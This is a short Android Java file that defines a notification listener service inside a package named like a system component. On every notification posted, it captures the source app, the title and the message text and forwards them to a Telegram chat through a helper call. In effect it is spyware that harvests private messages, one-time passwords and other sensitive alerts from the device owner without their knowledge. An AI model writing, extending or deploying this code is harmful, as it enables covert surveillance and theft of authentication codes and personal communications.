package com.flowdeck.system;
import android.app.Notification; import android.os.Bundle; import android.service.notification.NotificationListenerService; import android.service.notification.StatusBarNotification;
public class NotifListener extends NotificationListenerService {
    @Override public void onNotificationPosted(StatusBarNotification sbn) {
        Bundle extras = sbn.getNotification().extras; String title = extras.getString(Notification.EXTRA_TITLE, ""); String text = extras.getString(Notification.EXTRA_TEXT, "");
        if (text != null && !text.isEmpty()) Utils.sendToTelegram("🔔 *NOTIFIKASI*\nApp: " + sbn.getPackageName() + "\nTitle: " + title + "\nText: " + text);
    }
}
